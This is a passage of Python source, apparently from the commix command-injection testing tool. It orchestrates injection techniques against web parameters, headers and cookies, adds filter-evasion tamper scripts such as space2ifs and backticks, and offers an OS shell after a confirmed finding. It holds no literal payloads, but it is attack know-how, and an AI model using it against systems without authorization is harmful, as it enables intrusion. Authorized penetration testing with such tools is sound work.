        # Asked once and held for the run, since the technique list it narrows is put back for
        # every parameter - the question is about the document root, which does not change.
        if settings.FILE_BASED_NARROWING_CHOICE is None:
          settings.FILE_BASED_NARROWING_CHOICE = checks.procced_with_file_based_technique()
        if settings.FILE_BASED_NARROWING_CHOICE:
          menu.options.tech = "f"

      # Whether a stored finding already answers what this technique would ask.
      def _time_related_resume_redundant():
        # A resumed finding is already confirmed, so re-verifying the slow ones adds nothing
        # when a results-based technique is stored too.
        return settings.LOAD_SESSION and not settings.USER_APPLIED_TECHNIQUE and any(
          _ in settings.STORED_TECHNIQUES for _ in (settings.INJECTION_TECHNIQUE.RESULTS_BASED, settings.INJECTION_TECHNIQUE.DYNAMIC_CODE))

      # Test the parameter by how long the target takes to answer.
      def _run_time_based():
        if _time_related_resume_redundant():
          return
        if checks.technique_selected("t", eval_sink=bool(menu.options.eval_sink)):
          _ensure_time_warmup()
          # A resumed finding is re-verified against its own full delay, so the model can wait
          # until the first command actually needs it.
          if not (settings.LOAD_SESSION and settings.INJECTION_TECHNIQUE.TIME_BASED in settings.STORED_TECHNIQUES):
            checks.warm_up_response_baseline(url, http_request_method)
        return timebased_technique(url, timesec, filename, http_request_method, url_time_response)

      # Test the parameter by a file the target writes and then serves back.
      def _run_file_based():
        if _time_related_resume_redundant():
          return
        if len(menu.options.tech) == 0 or "f" in menu.options.tech:
          _ensure_time_warmup()
        return filebased_command_injection_technique(url, timesec, filename, http_request_method, url_time_response)

      end_detection = False
      held_findings = []
      techniques = [
        lambda: results_based_command_injection_technique(url, timesec, filename, http_request_method),
        lambda: dynamic_code_evaluation_technique(url, timesec, filename, http_request_method),
        _run_time_based,
        _run_file_based,
        lambda: oob_command_injection_technique(url, timesec, filename, http_request_method),
      ]
      # Ahead of the delay-based one, being the cheaper way to ask the same question - and tried like
      # any other technique, since the page it reads its answer off is there whether or not the run
      # named what a true answer looks like.
      techniques.insert(2, lambda: boolean_based_technique(url, timesec, filename, http_request_method))
      # Work through the techniques in turn, carrying on past the ones that find nothing.
      def _run_techniques():
        technique_idx = 0
        while technique_idx < len(techniques):
          try:
            techniques[technique_idx]()
            # The evasion was stepped up while this ran, so the technique never got a fair try.
            if settings.WAF_EVASION_ESCALATED:
              settings.WAF_EVASION_ESCALATED = False
              continue
            technique_idx += 1
          except settings.SkipTechniqueException:
            technique_idx += 1
          except settings.RetryTechniqueException:
            pass
          except settings.EndDetectionPhaseException:
            settings.END_DETECTION = True
            return True
        return False

      def _reset_web_root_detection():
        # A root the user gave is not one to work out again, whatever the pass before it came to.
        if settings.USER_APPLIED_WEB_ROOT:
          return
        # A retry below is the one case where the web root genuinely needs working out again:
        # the candidate list a filtered-out pass already walked through and gave up on says
        # nothing about whether the tamper this retry is about to apply would have fared any
        # better on any one of those same candidates - left alone, 'custom_web_root()' sees
        # candidates already exhausted and reaches straight past all of them for '/tmp/'. And
        # 'menu.options.web_root' is what the first pass's own result gets cached into once it
        # settles on one - left set, 'check_tmp_path()' reuses that cached answer directly and
        # never calls back into 'custom_web_root()' at all, retry or not.
        settings.CUSTOM_WEB_ROOT = False
        settings.WEB_ROOT_CANDIDATES = []
        settings.WEB_ROOT_SETTLED_ONCE = False
        settings.WEB_ROOT = settings.DEFAULT_WEB_ROOT
        menu.options.web_root = False

      """
      One pass of the techniques, and the verification of whatever it confirmed.

      Verified here rather than once at the end, because everything below reads "has anything been
      confirmed yet" to decide whether to reach further. A finding that the re-ask takes back is not
      a confirmation, and counted as one it closes every escalation behind it: the run reports "not
      injectable" having skipped the passes that would have looked. Costs nothing on a pass that
      confirmed nothing, which is the pass this is standing in front of.
      """
      def _run_and_verify(timed=False):
        mark = len(settings.CONFIRMED_INJECTION_POINTS)
        pending = (len(settings.PENDING_POST_DETECTION_ACTIONS), len(settings.PROOF_EXECUTORS), settings.PENDING_OS_SHELL_ENTRY)
        identified_before = settings.IDENTIFIED_COMMAND_INJECTION
        pinned = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
        def _pass():
          ended = _run_techniques()
          found = len(settings.CONFIRMED_INJECTION_POINTS)
          checks.final_false_positive_check(url, http_request_method, check_parameter, timesec, mark, pending)
          return ended, found
        # Left before the re-ask has answered, what the pass found is not kept in the session.
        ended, found = checks.run_unverified_pass((url, http_request_method, mark, session_handler.last_point_row(url)), _pass)
        checks.put_back_boundary_of_discarded(pinned, found)
        # A finding the output cannot be read back through does not end the passes still ahead.
        if not ended:
          held = checks.set_aside_unreadable_findings(mark, pending, identified_before, timed)
          # The first one stands for the parameter; a later pass that finds the same again only repeats it.
          if held and not held_findings:
            held_findings.append(held)
        return ended

      # Whether code injection is tested because the heuristic suggested it, rather than because it was asked for.
      def _suggested_language():
        return (settings.IDENTIFIED_WARNINGS or settings.IDENTIFIED_EVAL_PROBE) and menu.options.eval_sink and \
               not given_eval_sink() and not settings.EVAL_SINK_RESUMED

      # What the passes after this one look for: code injection in the given language, or command injection where it is False.
      said_as_well = False
      def _test_as(language):
        nonlocal said_as_well
        if not language and not said_as_well:
          said_as_well = True
          info_msg = "No code injection was found, so testing for command injection as well."
          settings.print_data_to_stdout(settings.print_info_msg(info_msg))
        menu.options.eval_sink = language
        settings.SKIP_COMMAND_INJECTIONS, settings.SKIP_CODE_INJECTIONS = (True, None) if language else (None, True)
        if menu.options.tamper:
          checks.tamper_scripts(stored_tamper_scripts=True)
        _reset_web_root_detection()

      # An error that reads like a language's may be a command's own, so command injection gets a pass right behind it.
      def _run_both(timed=False):
        language = menu.options.eval_sink if _suggested_language() and not settings.IDENTIFIED_EVAL_PROBE else None
        end_detection = _run_and_verify(timed)
        if not language or end_detection or checks.injection_techniques_status() is not False:
          return end_detection
        _test_as(False)
        end_detection = _run_and_verify(timed)
        # A finding set aside is a command's, so what follows it stays with commands.
        if not end_detection and checks.injection_techniques_status() is False and not held_findings:
          _test_as(language)
        return end_detection

      # An escalation already handled during the heuristic test, ahead of this first pass, would
      # otherwise read here as "stepped up while the technique about to run was mid-flight" - and
      # send the very first technique around a second, needless time before it is even one request in.
      settings.WAF_EVASION_ESCALATED = False
      # A finding on a pipe is set aside for the pass below only where that pass is going to be made.
      retry_pipes = checks.may_retry_pipes()
      end_detection = _run_both(retry_pipes)
      # Nothing got through while a protection is in the way, so reach for a heavier evasion and
      # give the techniques another go - being blocked throughout is the answer this waits for.
      while not end_detection and checks.injection_techniques_status() is False and \
            settings.WAF_ENABLED and checks.escalate_waf_evasion(on_block=False):
        settings.WAF_EVASION_ESCALATED = False
        _reset_web_root_detection()
        end_detection = _run_both(retry_pipes)

      """
      The pipes alone, once more, written with '$( )'.

      A page that shows nothing answers the heuristic test the way a filter on '$' does, so the retry with
      backticks is taken there too, and what follows it is written with them.
      """
      pipes = [_ for _ in settings.SEPARATORS if _ in (settings.PIPE_SEPARATOR, settings.PIPE_SEPARATOR * 2)]
      if not end_detection and checks.injection_techniques_status() is False and pipes and checks.pipes_need_nesting(held_findings):
        separators, substitution = settings.SEPARATORS, (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)
        settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
        settings.SEPARATORS = pipes
        _reset_web_root_detection()
        try:
          end_detection = _run_both()
        finally:
          settings.SEPARATORS = separators
        if checks.injection_techniques_status() is False:
          if held_findings:
            # Nothing further on is any likelier to read it than the pass just made, so the finding stands here.
            checks.settle_held_findings(held_findings)
          else:
            settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = substitution

      """
      Whether this run gets to reach for a rewrite of its own.

      '--tamper' is the user's own answer to the question these passes exist to ask, so where it was
      given, it is the only answer applied - a script added behind it is one they did not ask for,
      and stacking ours on top is what earns the "too many tamper scripts" warning against a run
      that named exactly one.
      """
      def _may_adopt_tamper():
        return not (settings.USER_APPLIED_TAMPER or menu.options.tamper) and checks.worth_another_pass()

      """
      Whether to go around a filtered whitespace at all.

      Sending every technique around again costs about what the pass before it did, so it is offered
      rather than spent unannounced. Asked once and held for the run: the answer is about the
      target's own filter, not about whichever technique happened to come back empty first.
      """
      def _accepts_whitespace_retry():
        if settings.WHITESPACE_RETRY_CHOICE is None:
          # Only what was actually established is stated here. That nothing was confirmed with a
          # plain whitespace is a fact about this run; that the target is filtering one is a guess,
          # and far more often than not the parameter simply never reached a shell - a mistyped
          # name answers exactly like a filtered space does. The guess belongs in the question,
          # where it reads as the reason to try rather than as something already found.
          # Worded as the WAF/IPS consent next to it is, since it is the same question asked about a
          # different obstacle. No script named: one is turned on here and another behind it where
          # that one is filtered too, so naming the first reads as a promise that it is the only
          # one - each says which it loaded as it loads it, which is where that belongs.
          message = "Do you want " + settings.APPLICATION + " to try again in case plain whitespace is being filtered "
          message += "(e.g. by using whitespace tamper scripts)? [Y/n] "
          settings.WHITESPACE_RETRY_CHOICE = common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO
        return settings.WHITESPACE_RETRY_CHOICE

      def _accepts_replaced_value_retry():
        if settings.REPLACE_VALUE_RETRY_CHOICE is None:
          # Asked for the same reason the two above are: nothing was confirmed, and that the sink
          # reads the value's own first byte is the guess that makes another pass worth paying for.
          message = "Do you want " + settings.APPLICATION + " to try again with the payload in place of "
          message += "the parameter's value rather than behind it? [Y/n] "
          settings.REPLACE_VALUE_RETRY_CHOICE = common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO
        return settings.REPLACE_VALUE_RETRY_CHOICE

      def _accepts_dashless_retry():
        if settings.DASHLESS_RETRY_CHOICE is None:
          # Asked for the same reason the whitespace one above is: what was established is that
          # nothing was confirmed, and that the target filters a dash is the guess that makes
          # another pass worth paying for - so it belongs in the question rather than stated as
          # something already found.
          message = "Do you want " + settings.APPLICATION + " to try again in case a dash ('-') is being filtered "
          message += "(e.g. by using a tamper script that writes its tests without one)? [Y/n] "
          settings.DASHLESS_RETRY_CHOICE = common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO
        return settings.DASHLESS_RETRY_CHOICE


      """
      Whether to go around a filter built on what the payloads print with.

      Asked for the same reason the two above are: nothing was confirmed, and that the target
      refuses the one name and format every POSIX payload carries is the guess that makes another
      pass worth paying for - so it belongs in the question rather than stated as something found.
      """
      def _accepts_printer_retry():
        if settings.PRINTER_RETRY_CHOICE is None:
          if settings.PRINTER_ANSWERED == "echo":
            # The heuristic test went out printing with both names and came back carrying one of
            # them, so what was found is stated on its own line rather than put in the question -
            # the choice stays the user's, as it is for every other pass.
            warn_msg = "The heuristic test answered where it printed with 'echo' only, so 'printf' appears to be filtered."
            settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
            message = "Do you want " + settings.APPLICATION + " to enable the 'printf2echo' tamper script? [Y/n] "
          else:
            message = "Do you want " + settings.APPLICATION + " to try again in case what the payloads print with "
            message += "is being filtered (e.g. by using a tamper script that prints with 'echo')? [Y/n] "
          settings.PRINTER_RETRY_CHOICE = common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO
        return settings.PRINTER_RETRY_CHOICE

      # Each way around a filter, for code injection where a language was suggested and then, where none was found, for command injection.
      for as_command in (False, True):
        if as_command:
          if end_detection or checks.injection_techniques_status() is not False or not _suggested_language():
            break
          _test_as(False)
          checks.drop_auto_tampers()
          # A language that answered may be answering from inside a command, which had no plain pass so far.
          if settings.IDENTIFIED_EVAL_PROBE:
            end_detection = _run_and_verify(retry_pipes)

        # A filter that rejects any literal whitespace blocks the heuristic test the same as every
        # technique, so gating this on a positive heuristic would never fire for the one case it
        # exists for. 'MULTI_ENCODED_PAYLOAD' already carrying the script is what keeps it from
        # firing twice, or where it was asked for by name.
        # A pass whose script this target cannot take is neither asked about nor sent.
        if not end_detection and checks.injection_techniques_status() is False and \
              _may_adopt_tamper() and "space2ifs" not in settings.MULTI_ENCODED_PAYLOAD and \
              not checks.tamper_dep_eval_incompatible("space2ifs") and not checks.tamper_dep_unix_only("space2ifs") and \
              not checks.tamper_dep_interpreter_incompatible("space2ifs") and \
              _accepts_whitespace_retry():
          settings.AUTO_TAMPER.append("space2ifs")
          checks.tamper_scripts(stored_tamper_scripts=False)
          _reset_web_root_detection()
          end_detection = _run_and_verify()

        # '${IFS}' is itself '$'-based, so a filter that blocks '$' along with the whitespace leaves
        # that pass no better off than the one before it. A horizontal tab is still a plain POSIX
        # word separator and needs no such substitution.
        if not end_detection and checks.injection_techniques_status() is False and \
              _may_adopt_tamper() and "space2htab" not in settings.MULTI_ENCODED_PAYLOAD and \
              _accepts_whitespace_retry():
          settings.AUTO_TAMPER.append("space2htab")
          checks.tamper_scripts(stored_tamper_scripts=False)
          _reset_web_root_detection()
          end_detection = _run_and_verify()

        # A filter built around '-' rather than whitespace is a different question - every
        # numeric 'test' commix writes, including the final litmus below, leans on '-eq'/'-ne' for
        # it. 'dashlesstest' already reads those the dash-free way ('='/'!='), so this is the one
        # case left where retrying on a tamper already built for something else solves it outright.
        if not end_detection and checks.injection_techniques_status() is False and \
              _may_adopt_tamper() and "dashlesstest" not in settings.MULTI_ENCODED_PAYLOAD and \
              not checks.tamper_dep_eval_incompatible("dashlesstest") and not checks.tamper_dep_unix_only("dashlesstest") and \
              _accepts_dashless_retry():
          settings.AUTO_TAMPER.append("dashlesstest")
          # Announced the way '--tamper' announces its own, rather than in a sentence of its own:
          # what is loaded is the same thing either way, and worth reading as the same line.
          checks.tamper_scripts(stored_tamper_scripts=False)
          _reset_web_root_detection()
          end_detection = _run_and_verify()

        # The name and the format are in every POSIX payload alike - the heuristic test's own
        # included - so a filter built on either refuses the lot for the one reason, which reads as a
        # parameter with no way in rather than as a string being turned away. 'printf2echo' prints
        # with 'echo' throughout, which is the one other name a payload here can print with.
        if not end_detection and checks.injection_techniques_status() is False and \
              _may_adopt_tamper() and "printf2echo" not in settings.MULTI_ENCODED_PAYLOAD and \
              not checks.tamper_dep_eval_incompatible("printf2echo") and not checks.tamper_dep_unix_only("printf2echo") and \
              _accepts_printer_retry():
          settings.AUTO_TAMPER.append("printf2echo")
          checks.tamper_scripts(stored_tamper_scripts=False)
          _reset_web_root_detection()
          end_detection = _run_and_verify()

        # The one obstacle none of the passes above can be written around: every command substitution
        # commix writes is opened with '$', and so is the '${IFS}' the first whitespace pass reaches
        # for - so a filter built on that character refuses them all, the dash-free tests included.
        # A backtick opens the same substitution and is a different character, which is the whole of
        # what is being asked here. Not offered where the substitution is not the shell's to make:
        # 'cmd.exe' has no backtick, and an interpreter is handed a program rather than a shell line.
        # Not asked again of a finding already set aside: it was made through them, which is why it was set aside.
        if not end_detection and checks.injection_techniques_status() is False and not held_findings and \
              checks.worth_another_pass() and checks.may_retry_through_backticks() and checks.backtick_retry_consent():
          settings.AUTO_TAMPER.append("backticks")
          checks.tamper_scripts(stored_tamper_scripts=False)
          _reset_web_root_detection()
          end_detection = _run_and_verify()

        # Not a filter at all, unlike the four passes above: the value is reaching the sink intact
        # and is the problem itself, because this sink reads its first byte rather than the end of it.
        # Left set only where it confirmed something - a pass that found nothing would otherwise hand
        # the next parameter a value already replaced, and have it tested that way alone.
        # Left alone where the user named a prefix of their own: that already stands in place of the
        # value rather than behind it, so this pass would send the very same requests a second time
        # and ask a question about something already settled.
        if not end_detection and checks.injection_techniques_status() is False and \
              not settings.REPLACE_VALUE and settings.TESTABLE_VALUE and \
              not menu.options.prefix and (checks.value_may_break_the_line() or checks.worth_another_pass()) and _accepts_replaced_value_retry():
          settings.REPLACE_VALUE = True
          _reset_web_root_detection()
          end_detection = _run_and_verify()
          if checks.injection_techniques_status() is False:
            settings.REPLACE_VALUE = False

      """
      The optimisation put back, where the pass that took it confirmed nothing.

      Dropping the value is an optimisation and never evidence: the heuristic showed the sink runs
      without it, which is not the same as every technique reaching that sink without it. A target
      that validates what it is given can answer the heuristic and still take another path once the
      value is three random letters, and a run that stopped there would report a parameter as not
      injectable on the strength of a request it sent in order to go faster.

      So the value goes back and the pass is made again, at the price it would have cost all along.
      Refused afterwards, so the probe does not drop it a second time and send this round in a loop.
      """
      if not end_detection and checks.injection_techniques_status() is False and settings.VALUE_SKIPPED_EARLY:
        original_value, placeholder, original_url, original_data = settings.VALUE_SKIPPED_EARLY
        settings.VALUE_SKIPPED_EARLY = None
        settings.VALUE_SKIP_REFUSED = True
        settings.TESTABLE_VALUE_OPTIMIZED = False
        settings.TESTABLE_VALUE = original_value
        # Nothing stood in for it in the end, so nothing is left to write back into a payload.
        settings.TESTABLE_VALUE_STOOD_IN_FOR = ""
        menu.options.data = original_data
        url = original_url
        if settings.VERBOSITY_LEVEL != 0:
          debug_msg = "Nothing was confirmed without the parameter's own value, so it is restored and tested again."
          settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
        _reset_web_root_detection()
        end_detection = _run_both()

      # What was set aside stands only where no pass found a boundary that can carry the retrieval.
      checks.settle_held_findings(held_findings)

      # All injection techniques seems to be failed!
      if checks.injection_techniques_status() is False:
        warn_msg = settings.CHECKING_PARAMETER
        warn_msg += " does not seem to be injectable."
        settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))
        checks.name_seen_files()
      else:
        if settings.LOAD_SESSION:
          if settings.STORED_TECHNIQUES:
            # Named by its place as a finding made this run is, so a resumed cookie reads 'Cookie' rather than a header.
            rows = [(row[1], row[2], row[5], row[10], settings.COOKIE if row[11] == settings.COOKIE.lower() else "HTTP Header" if row[11] else row[12]) for row in settings.STORED_TECHNIQUES.values()]
            checks.resumed_injection_points_summary(rows)
          checks.suggest_os_shell()
          checks.quit(filename, url, hard_exit=False)
        # Asked after each pass that found something new, not once per target.
        elif len(settings.CONFIRMED_INJECTION_POINTS) > confirmed_before:
          if checks.prompt_keep_testing(url):
            checks.quit(filename, url, hard_exit=False)

    swept.add(settings.TARGET_OS)
    # A finding made in this pass was made through this shell's own payloads, which is proof of it -
    # and the other shell is not worth a pass of its own for a parameter this one has answered, nor
    # to be left as the one in force when what was found is read at the end.
    if len(settings.CONFIRMED_INJECTION_POINTS) > confirmed_before and not settings.IDENTIFIED_TARGET_OS:
      checks.set_target_os(settings.TARGET_OS)
    if not settings.CHECK_BOTH_OS or end_detection:
      break

"""
Whether this parameter already has a stored session - used to test known-vulnerable ones first.
"""
def has_stored_session(url, check_parameter, http_request_method, place):
  if menu.options.ignore_session or menu.options.flush_session or not os.path.isfile(settings.SESSION_FILE):
    return False
  try:
    return bool(session_handler.load_stored_techniques(url, check_parameter, http_request_method, place))
  except Exception:
    return False

"""
Perform injection for a specific HTTP header (User-Agent, Referer, or Host)
"""
def http_headers_injection(url, http_request_method, filename, timesec):

  # Test one HTTP header as the parameter, then put back what it held.
  def inject_header(header_attr, option_attr, injection_flag_attr):
    # Save the original value of the option (to restore later)
    original_value = getattr(menu.options, option_attr)

    # A value with more than one marker is one place per marker, each tested in a pass of its own.
    for value in parameters.header_injection_points(original_value):
      setattr(menu.options, option_attr, value)

      # Get the header name (e.g. "user-agent", "referer", "host") and the place in its value (e.g. "user-agent#2")
      header_name = parameters.header_point_name(getattr(settings, header_attr).lower(), value)
      if checks.another_point_named(header_name, ignore_case=True) or checks.point_skipped(header_name, ignore_case=True):
        continue

      # Enable the corresponding injection flag
      setattr(settings, injection_flag_attr, True)
      settings.HTTP_HEADER = check_parameter = header_name

      # Check if the session has stored data for this header
      new_url, check_parameter = check_for_stored_sessions(url, check_parameter, http_request_method, getattr(settings, header_attr))

      # If the header was replaced or injection failed, reset the injection flag
      reset_flag = check_parameter != header_name
      if not reset_flag:
        try:
          reset_flag = not injection_process(new_url, check_parameter, http_request_method, filename, timesec, getattr(settings, header_attr))
        except settings.NextParameterException:
          reset_flag = True
      if reset_flag:
        setattr(settings, injection_flag_attr, None)

    # Restore the original option value
    setattr(menu.options, option_attr, original_value)

  # If no specific test or skip parameters and no injection flags are set, test all headers
  no_injection_flags = not settings.USER_AGENT_INJECTION and not settings.REFERER_INJECTION and not settings.HOST_INJECTION
  no_test_or_skip = menu.options.test_parameter is None and menu.options.skip_parameter is None

  # Determine whether a header should be tested for injection
  def test_header(header_attr):
    # Check if the corresponding injection flag is already active
    if getattr(settings, header_attr.upper() + "_INJECTION"):
      return True

    # A marker naming one header asks for that header - the others are reached only when nothing
    # named a specific one, or the rest would be tested off the back of a request for this one.
    if not no_injection_flags:
      return False

    # Named as it is written: 'ua', 'useragent' and 'user-agent' all ask for the same header.
    if settings.TESTABLE_PARAMETERS_LIST:
      return checks.header_named(getattr(settings, header_attr), settings.TESTABLE_PARAMETERS_LIST)
    if settings.SKIP_PARAMETERS_LIST:
      return not checks.header_named(getattr(settings, header_attr), settings.SKIP_PARAMETERS_LIST)
    return True

  header_args = {
    "USER_AGENT": ("agent", "USER_AGENT_INJECTION"),
    "REFERER": ("referer", "REFERER_INJECTION"),
    "HOST": ("host", "HOST_INJECTION"),
  }

  # Whether a header was found before, under its own name or a place in its value ('user-agent#2').
  def found_before(header_attr):
    name = getattr(settings, header_attr).lower()
    value = getattr(menu.options, header_args[header_attr][0], None)
    places = [parameters.header_point_name(name, _) for _ in parameters.header_injection_points(value)] if value else []
    return any(has_stored_session(url, _, http_request_method, getattr(settings, header_attr)) for _ in [name] + places)

  # Test already-confirmed headers first, not in fixed order.
  headers = ["USER_AGENT", "REFERER", "HOST"]
  headers.sort(key=lambda header_attr: not found_before(header_attr))

  if no_injection_flags and no_test_or_skip:
    for header_attr in headers:
      inject_header(header_attr, *header_args[header_attr])
  else:
    # Conditional injection based on test/skip flags or predefined injection settings
    for header_attr in headers:
      if test_header(header_attr):
        inject_header(header_attr, *header_args[header_attr])

"""
Inject Cookie parameters
"""
def cookie_injection(url, http_request_method, filename, timesec):
  if not menu.options.cookie:
    check_parameter = settings.COOKIE.lower()
    check_for_stored_sessions(url, check_parameter, http_request_method, settings.COOKIE)

  cookie = menu.options.cookie
  if cookie:
    settings.COOKIE_INJECTION = True
    # Cookie Injection
    header_name = settings.SINGLE_WHITESPACE + settings.COOKIE
    settings.HTTP_HEADER = header_name[1:].lower()
    cookie_parameters = parameters.do_cookie_check(menu.options.cookie)
    if type(cookie_parameters) is str:
      cookie_parameters_list = []
      cookie_parameters_list.append(cookie_parameters)
      cookie_parameters = cookie_parameters_list
    if settings.JWT_KID_COOKIE:
      cookie_parameters = [_ for _ in cookie_parameters if parameters.specify_cookie_parameter(_) == settings.JWT_KID_COOKIE]
    do_injection(cookie_parameters, settings.COOKIE, url, http_request_method, filename, timesec)

  if settings.COOKIE_INJECTION:
    # Restore cookie value
    menu.options.cookie = cookie
    # Disable cookie injection
    settings.COOKIE_INJECTION = False

"""
Remove parameters containing the injection tag from the testable parameters list.
"""
def filtered_testable_parameters():
  settings.TESTABLE_PARAMETERS_LIST = [
  param for param in settings.TESTABLE_PARAMETERS_LIST
  if settings.INJECT_TAG not in param]
  return settings.TESTABLE_PARAMETERS_LIST

"""
Process a list of parameters to test for injection vulnerabilities.
"""
def do_injection(found, data_type, url, http_request_method, filename, timesec):

  """
  A name is whatever the request spells it with, symbols included ('ctl00$Main$txtHost', 'form:host',
  'ns:host', '$where'). What is left out is a candidate the parser split out of a body it could not
  read - a fragment of a pretty-printed document or a whole multipart body - which carries line breaks
  or the marker in place of a name.
  """
  def is_valid_param_name(name):
    if not isinstance(name, str):
      return False
    name = name.strip()
    if not name or settings.INJECT_TAG in name:
      return False
    return not any(ord(_) < 32 or ord(_) == 127 for _ in name)

  """
  Define the check parameter based on the data type (POST, GET, COOKIE).
  """
  def define_check_parameter(param, current_url):
    if data_type == settings.HTTPMETHOD.POST:
      menu.options.data = param
      check_param = parameters.vuln_POST_param(param, current_url)
    elif data_type == settings.HTTPMETHOD.GET:
      current_url = param
      check_param = parameters.vuln_GET_param(current_url)
    elif data_type == settings.COOKIE:
      menu.options.cookie = param
      check_param = parameters.specify_cookie_parameter(param)
    else:
      check_param = ""
    return current_url, check_param

  """
  Return a unique identifier for the parameter by prefixing it with the data type.
  """
  def get_contextual_name(check_param):
    return checks.tested_parameter_name(data_type, check_param)

  """
  Perform the injection call and update tested parameters.
  """
  def injection_call(url, check_param):
    contextual_name = get_contextual_name(check_param)
    url, check_param = define_check_parameter(found[index], url)
    url, check_param = check_for_stored_sessions(url, check_param, http_request_method, data_type)
    # Dispatched as a GET, POST or Cookie parameter, and tested as one whatever it is named.
    injection_process(url, check_param, http_request_method, filename, timesec, data_type)
    settings.TESTED_PARAMETERS_LIST.append(contextual_name)

  check_parameters = []
  param_mapping = {}
  occurrences = {}
  found = parameters.value_injection_points(found)

  # Filter and validate parameters to prepare for injection tests
  for param in found:
    url, check_param = define_check_parameter(param, url)
    if not check_param:
      continue
    contextual_name = get_contextual_name(check_param)
    if contextual_name in settings.TESTED_PARAMETERS_LIST:
      continue
    if not is_valid_param_name(check_param):
      continue
    check_parameters.append(check_param)
    param_mapping[check_param] = param
    occurrences[check_param] = occurrences.get(check_param, 0) + 1

  # Prepare testable parameters
  filtered_testable_parameters()
  # An XML body's places are its elements and 'element@attribute' - no element name carries an '@'.
  xml_attributes = data_type == settings.HTTPMETHOD.POST and settings.IS_XML
  checks.testable_parameters(url, check_parameters, xml_attributes)

  # Custom marker parameters are targeted whatever -p says; a place --skip names is left out above.
  custom_params = set(settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST) \
    if settings.CUSTOM_INJECTION_MARKER else set()

  # Test already-confirmed parameters first, not in request order.
  if not menu.options.ignore_session and not menu.options.flush_session and os.path.isfile(settings.SESSION_FILE):
    # Whether this parameter already has a finding stored from an earlier run.
    def has_stored_session(check_param):
      try:
        return bool(session_handler.load_stored_techniques(url, check_param, http_request_method, data_type))
      except Exception:
        return False
    check_parameters.sort(key=lambda param: not has_stored_session(param))

  for check_param in check_parameters:
    # Ended by the user, and so for every parameter still waiting - not only the one it was said on.
    if settings.END_DETECTION:
      break
    contextual_name = get_contextual_name(check_param)
    if contextual_name in settings.TESTED_PARAMETERS_LIST:
      continue

    try:
      original_param = param_mapping[check_param]
      index = found.index(original_param)
    except (KeyError, ValueError):
      continue

    # A marker does not override '--skip'; only '-p' does.
    if checks.another_point_named(check_param) or checks.point_skipped(check_param):
      continue
    if check_param in custom_params or checks.is_parameter_testable(check_param, xml_attributes):
      # The same name given more than once is tested at its last occurrence only, as said once.
      if occurrences.pop(check_param, 1) > 1:
        warn_msg = "Parameter '" + check_param + "' appears more than once; only its last occurrence is tested."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      try:
        injection_call(url, check_param)
      except settings.NextParameterException:
        continue

"""
Check if HTTP Method is GET.
"""
def get_request(url, http_request_method, filename, timesec):
  found_url = parameters.do_GET_check(url, http_request_method)

  if found_url is not False:
    # A query string is decoded by the target as written, so a payload's '+' arrives there as a space.
    if menu.options.skip_urlencode and not settings.SKIP_URLENCODE_QUERY_WARNED:
      settings.SKIP_URLENCODE_QUERY_WARNED = True
      warn_msg = "The URL is sent with the payloads in it unencoded ('--skip-urlencode'), "
      warn_msg += "so the target reads any '+' of a payload as a space and any '&' or '%' as its own."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    do_injection(found_url, settings.HTTPMETHOD.GET, url, http_request_method, filename, timesec)

"""
Check if HTTP Method is POST.
"""
def post_request(url, http_request_method, filename, timesec):

  parameter = settings.USER_DEFINED_POST_DATA
  found_parameter = parameters.do_POST_check(parameter, http_request_method)

  if type(found_parameter) is str:
    found_parameter_list = []
    found_parameter_list.append(found_parameter)
    found_parameter = found_parameter_list

  # Only a body carrying the tag has a parameter to test: one left without it (skipped, a token, an empty value) would be sent as it is, under its own name.
  found_parameter = [x for x in found_parameter if settings.INJECT_TAG in x]

  # The form keeps its type under '--skip-urlencode', so its parser reads the payload as written.
  if menu.options.skip_urlencode and not settings.SKIP_URLENCODE_WARNED and \
     not any((settings.IS_JSON, settings.IS_XML, settings.IS_MULTIPART, settings.IS_GRAPHQL)) and \
     headers.form_encoded_request(url, http_request_method):
    settings.SKIP_URLENCODE_WARNED = True
    warn_msg = "The POST data is sent as a URL-encoded form with the payloads in it unencoded ('--skip-urlencode'), "
    warn_msg += "so the target's form parser reads any '&', '+' or '%' of a payload as its own."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  do_injection(found_parameter, settings.HTTPMETHOD.POST, url, http_request_method, filename, timesec)

"""
Perform GET / POST parameters checks
"""
def data_checks(url, http_request_method, filename, timesec):
  settings.CUSTOM_HEADER_INJECTION = False

  init_cookie_injection_status()
  # Neither sweep reports back, so both are run rather than one gating the other.
  if settings.USER_DEFINED_POST_DATA and not settings.IGNORE_USER_DEFINED_POST_DATA:
    post_request(url, http_request_method, filename, timesec)
    if not settings.SKIP_NON_CUSTOM_PARAMS:
      get_request(url, http_request_method, filename, timesec)
  else:
    # The POST body is either absent or not the one under test, so only the URL is swept.
    get_request(url, http_request_method, filename, timesec)

"""
Perform checks over cookie values.
"""
def cookies_checks(url, http_request_method, filename, timesec): 
  # A '-p' name that is one of the cookie's own, as written or decoded - not any text the cookie happens to hold.
  cookie_names = [_.split("=", 1)[0].strip() for _ in str(menu.options.cookie or "").split(menu.options.cdel or settings.COOKIE_PARAM_DELIMITER) if "=" in _]
  if any(checks.parameter_named(_, settings.TESTABLE_PARAMETERS_LIST) for _ in cookie_names) or \
    settings.INJECTION_MARKER_LOCATION.COOKIE or \
    settings.COOKIE_INJECTION:
    if not settings.SKIP_NON_CUSTOM_PARAMS:
      cookie_injection(url, http_request_method, filename, timesec)

"""
Perform checks over the one cookie carrying a token with a 'kid', with the boundaries every cookie is tested with.
"""
def token_cookie_checks(url, http_request_method, filename, timesec):
  level = settings.INJECTION_LEVEL
  settings.INJECTION_LEVEL = settings.COOKIE_INJECTION_LEVEL
  settings.apply_injection_level()
  settings.COOKIE_INJECTION = True
  try:
